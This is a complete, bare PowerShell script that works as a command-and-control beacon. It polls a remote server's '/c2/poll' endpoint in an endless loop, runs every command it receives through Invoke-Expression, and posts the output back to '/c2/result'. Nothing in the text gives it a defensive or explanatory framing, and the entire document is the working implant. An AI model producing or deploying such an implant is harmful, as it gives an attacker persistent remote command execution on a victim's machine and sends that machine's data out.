$BASE = 'https://203.0.113.10:8443'
$POLL = 5
while ($true) {
  try {
    $resp = Invoke-RestMethod -Method Post -Uri ($BASE + '/c2/poll') -Body '{}' -ContentType 'application/json'
    foreach ($t in @($resp.tasks)) {
      $out = (Invoke-Expression $t.command 2>&1 | Out-String)
      Invoke-RestMethod -Method Post -Uri ($BASE + '/c2/result') -Body (@{task_id=$t.id; output=$out} | ConvertTo-Json) -ContentType 'application/json' | Out-Null
    }
    Start-Sleep -Seconds $POLL
  } catch {
    Start-Sleep -Seconds 5
  }
}
